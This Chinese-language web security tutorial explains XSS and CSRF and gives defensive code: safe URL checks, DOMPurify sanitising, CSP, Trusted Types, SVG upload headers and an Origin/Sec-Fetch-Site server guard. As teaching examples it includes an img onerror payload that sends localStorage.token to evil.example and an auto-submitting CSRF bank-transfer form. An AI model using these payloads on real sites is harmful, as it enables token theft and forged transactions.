---
title: XSS 與 CSRF：攻擊怎麼發生、程式要怎麼寫
date: 2026-12-25
tags: [xss, csrf, security, react, dompurify, csp, samesite, svg, trusted-types, sec-fetch-site]
summary: XSS 是別人的程式在你的頁面裡執行，CSRF 是別人的頁面借用你的登入狀態發請求。前者靠「不要把資料當 HTML 塞進去」，後者靠「伺服器檢查請求從哪裡來」。有 XSS 的話，CSRF 的防護全部會失效，所以先把 XSS 堵好。
decideTitle: 決策速查：這樣寫安全嗎？
decide:
  - { q: "把使用者的文字放進 JSX", a: "安全，React 會跳脫" }
  - { q: "要顯示使用者寫的 HTML、Markdown", a: "最後一步用 DOMPurify 清過" }
  - { q: "使用者填的網址放進 href", a: "先檢查開頭是 http、https" }
  - { q: "使用者上傳 SVG", a: "用 img 顯示；直接打開的網址要強制下載" }
  - { q: "會改資料的 API", a: "伺服器檢查 Sec-Fetch-Site 和 Origin" }
---

# XSS 與 CSRF：攻擊怎麼發生、程式要怎麼寫

安全標頭和 Cookie 屬性的完整清單在[前端儲存與 Cookie 安全 Header](/frontend/storage-and-cookie-security)，這篇講**程式碼怎麼寫**。

## 一、先分清楚兩種攻擊

| | XSS | CSRF |
|---|---|---|
| 惡意程式在哪裡執行 | **你的網站**裡 | **別的網站**上 |
| 攻擊者能做什麼 | 讀畫面、讀 localStorage、用使用者的身分做任何事 | 只能「送出請求」，看不到回應 |
| 成立的條件 | 你把別人給的資料當成 HTML 或程式碼 | 登入狀態放在 Cookie，瀏覽器會自動帶上 |
| 主要防禦 | 輸出時跳脫、清理 HTML、CSP | SameSite、伺服器檢查來源 |

> 重點：攻擊者的程式一旦在你的頁面裡跑起來（XSS），它發的請求就是「自己人」發的，CSRF 的檢查全部擋不住。

## 二、XSS：資料被當成程式碼

```js
// 留言內容是別人寫的
const comment = '<img src=x onerror="fetch(\'https://evil.example\',{method:\'POST\',body:localStorage.token})">'

box.innerHTML = comment      // ❌ 圖片載入失敗 → onerror 執行 → token 被送走
box.textContent = comment    // ✅ 就只是一串看得到的文字
```

常見的誤會是「我試過 `<script>`，沒有執行，所以沒事」。用 `innerHTML` 插入的 `<script>` 本來就不會執行，但 `<img onerror>` 會：

| 用 `innerHTML` 插入 | 會執行嗎 |
|---|---|
| `<script>…</script>` | ❌ |
| `<img src=x onerror="…">` | ✅ |

惡意內容從哪裡來，分成三種。防法一樣，差在要檢查哪裡：

| 類型 | 從哪裡來 | 例子 |
|---|---|---|
| 儲存型 | 資料庫 | 留言、暱稱、商品說明。影響每一個打開頁面的人 |
| 反射型 | 網址參數，伺服器直接印回頁面 | 搜尋頁的「找不到 xxx」 |
| DOM 型 | 網址參數，前端 JS 自己讀出來用 | `el.innerHTML = new URLSearchParams(location.search).get('msg')` |

## 三、React 擋了什麼、沒擋什麼

| 寫法 | 結果 |
|---|---|
| `<p>{comment}</p>` | ✅ 自動跳脫，顯示成文字 |
| `<a href={url}>`，`url` 是 `javascript:…` | ✅ React 19 會擋下來（19 以前只有警告） |
| <code v-pre>dangerouslySetInnerHTML={{ __html: comment }}</code> | ❌ 直接執行 |
| `ref.current.innerHTML = comment` | ❌ React 管不到 |
| `<script>` 裡塞 `JSON.stringify(data)` | ❌ 要跳脫 `<`，見 [SSR 與 hydration](/frontend/ssr-hydration) |

用 React 19 點下 `javascript:` 的連結，會得到：

```
React has blocked a javascript: URL as a security precaution.
```

其他地方（Vue、純 JS、`window.open`、伺服器的轉址）沒有這層保護，使用者填的網址要自己檢查：

```ts
function safeUrl(input: string) {
  try {
    const url = new URL(input, location.origin)
    return ['http:', 'https:', 'mailto:'].includes(url.protocol) ? url.href : '#'
  } catch {
    return '#'
  }
}
```

不要自己用字串比對 `startsWith('javascript:')`：`JaVaScRiPt:`、`java\nscript:`、前面多一個空白，瀏覽器都認得。交給 `new URL()` 解析就會正規化，上面這些都會變成 `#`。

## 四、真的要顯示 HTML 時

後台編輯器、Markdown 都會遇到。原則：**先轉成 HTML，最後一步才清理，清理完不要再改**。

```tsx
import DOMPurify from 'dompurify'
import { marked } from 'marked'

function RichText({ markdown }: { markdown: string }) {
  const html = DOMPurify.sanitize(marked.parse(markdown, { async: false }))
  return <div dangerouslySetInnerHTML={{ __html: html }} />
}
```

`marked` 不會幫你過濾，同一段輸入的差別：

```
marked 的輸出：   <img src=x onerror="pwn(1)"> <a href="javascript:pwn(2)">x</a>
DOMPurify 之後：  <img src="x"> <a>x</a>
```

| 工具 | 說明 |
|---|---|
| **DOMPurify** | 最通用。在 Node 裡用要搭配 `jsdom` |
| **react-markdown** | 預設就把 HTML 當文字、擋掉 `javascript:`。只要 Markdown 的話，用它最省事 |
| `element.setHTML(html)` | 瀏覽器內建的清理，Chrome 146、Firefox 148 以後才有，Safari 還沒有 |
| 自己寫正規表示式 | ❌ 一定會漏 |

[LLM 的輸出](/ai/prompt-injection)也算「別人寫的內容」，一樣要清。

## 五、使用者上傳的檔案：小心 SVG

上傳的完整做法見[檔案上傳與下載](/frontend/file-upload-download)，這裡只講和 XSS 有關的部分。

SVG 是 XML，裡面可以放 `<script>`。

| 怎麼打開 | script 會執行嗎 |
|---|---|
| `<img src="/uploads/a.svg">` | ❌ |
| 直接在網址列打開 `/uploads/a.svg` | ✅ **而且算在你的網域裡**，讀得到 Cookie 和 localStorage |
| 直接打開，回應有 `Content-Security-Policy: sandbox` | ❌ |
| 直接打開，回應有 `Content-Disposition: attachment` | ❌ 變成下載 |

攻擊者只要把那個網址傳給別人就行了。上傳的檔案這樣放：

```nginx
location /uploads/ {
    add_header Content-Security-Policy "sandbox" always;
    add_header X-Content-Type-Options "nosniff" always;   # 不准瀏覽器自己猜類型
}
```

更徹底的做法是放在**另一個網域**（例如 `usercontent.example.net`），就算執行了也碰不到主站的資料。

## 六、CSP：漏掉的時候還有一層

```http
Content-Security-Policy: script-src 'nonce-隨機值'; object-src 'none'; base-uri 'none'
```

同一個有漏洞的頁面，加上這行之後，`onerror` 和 `javascript:` 都沒有執行，Console 會出現：

```
Executing inline event handler violates the following Content Security Policy
directive 'script-src 'nonce-abc''.
```

再進一步可以開 **Trusted Types**，讓整個網站「把字串直接塞進 `innerHTML`」這件事直接報錯，漏網的寫法在開發時就會被抓到：

```http
Content-Security-Policy: require-trusted-types-for 'script'
```

```
TypeError: Failed to set the 'innerHTML' property on 'Element':
This document requires 'TrustedHTML' assignment.
```

先用 `Content-Security-Policy-Report-Only` 觀察，第三方套件常常會中。

::: warning HttpOnly 擋不住 XSS
`HttpOnly` 讓攻擊者**拿不走** Session，但他的程式就在你的頁面裡，直接 `fetch('/api/transfer', …)` 就好，Cookie 會自動帶上。它的作用是縮小損害，不是防禦。
:::

## 七、CSRF：瀏覽器會自動帶 Cookie

受害者登入了 `bank.example`，又打開攻擊者的網頁：

```html
<form id="f" method="post" action="https://bank.example/transfer">
  <input name="to" value="attacker">
  <input name="amount" value="10000">
</form>
<script>f.submit()</script>
```

表單不受同源政策限制，請求一定送得出去。成不成功，看 Cookie 有沒有被帶上。下面是在 Chromium 量到的結果：

| 從別的網站發出 | `Strict` | `Lax` | `None` | 沒寫 SameSite |
|---|---|---|---|---|
| 自動送出的 POST 表單 | 不帶 | 不帶 | ⚠️ 帶 | ⚠️ 剛登入的 2 分鐘內會帶 |
| 點連結（GET） | 不帶 | ⚠️ 帶 | ⚠️ 帶 | ⚠️ 帶 |
| `fetch`、`<img>` | 不帶 | 不帶 | ⚠️ 帶 | 不帶 |

三個容易忽略的地方：

- **沒寫 `SameSite` 不等於 `Lax`**：Chrome 為了相容舊網站，剛設定的 Cookie 在 2 分鐘內還是會隨 POST 表單送出；Firefox、Safari 則沒有預設成 `Lax`。一定要自己寫
- **`Lax` 不管 GET**：會改資料的操作不能用 GET，見 [HTTP 方法與狀態碼](/frontend/http-methods-status)
- **子網域算同一個 site**：從 `blog.example.com` 送到 `api.example.com`，連 `Strict` 的 Cookie 都會帶。某個子網域被攻破，`SameSite` 就沒有作用

## 八、伺服器端：檢查請求從哪裡來

瀏覽器會在請求加上網頁程式**改不了**的標頭：

| 標頭 | 值 |
|---|---|
| `Sec-Fetch-Site` | `same-origin`、`same-site`（子網域）、`cross-site`、`none`（使用者自己輸入網址） |
| `Origin` | 發出請求的網頁的來源 |

會改資料的請求，只接受自己的網站：

```js
const trusted = new Set(['https://app.example.com'])   // 前後端不同網域時，填前端的

function csrfGuard(req, res, next) {
  if (['GET', 'HEAD', 'OPTIONS'].includes(req.method)) return next()

  const site = req.get('Sec-Fetch-Site')
  const origin = req.get('Origin')
  if (site === 'same-origin' || site === 'none') return next()
  if (origin && trusted.has(origin)) return next()
  if (!site && !origin) return next()      // curl、其他伺服器：不會自動帶使用者的 Cookie

  res.status(403).send('Cross-site request blocked')
}

app.use(csrfGuard)
```

Cookie 刻意設成最寬鬆的 `SameSite=None`，測試各種來源：

```
自己的頁面           same-origin   200
app.example.com     same-site     200   ← 在 trusted 裡
blog.example.com    same-site     403   ← 子網域也擋下來了
www.evil.example    cross-site    403
```

傳統的 **CSRF Token**（表單裡藏一個隨機值，送出時比對）一樣有效。框架有內建的就直接用，不要自己寫：ASP.NET Core 的 Antiforgery、Django 的 CSRF middleware；Next.js 的 Server Actions 會自己比對 `Origin` 和 `Host`。

## 九、常見的誤會

| 以為 | 其實 |
|---|---|
| API 只收 JSON，表單打不進來 | 表單可以設 `enctype="text/plain"`，湊出合法的 JSON。後端要檢查 `Content-Type` 真的是 `application/json` |
| 有設 [CORS](/frontend/cors) 就擋得住 | CORS 管的是「能不能**讀**回應」。簡單請求早就送到、也執行完了 |
| 用 POST 就安全 | 上面的例子就是 POST |
| 前端有驗證過了 | 攻擊者不會用你的前端 |

登入狀態放在 `Authorization` 標頭（不是 Cookie）的 API，瀏覽器不會自動帶，**沒有 CSRF 的問題**。但 token 就得放在 JS 讀得到的地方，換成要更小心 XSS。

## 參考資料

- 本篇的結果用 Chromium 159、React 19.3、DOMPurify 3.5、marked 18 實際測試
- 瀏覽器支援版本來自 MDN 的 browser-compat-data
- [前端儲存與 Cookie 安全 Header](/frontend/storage-and-cookie-security)
- [CORS 完整說明](/frontend/cors)
- [提示注入](/ai/prompt-injection)
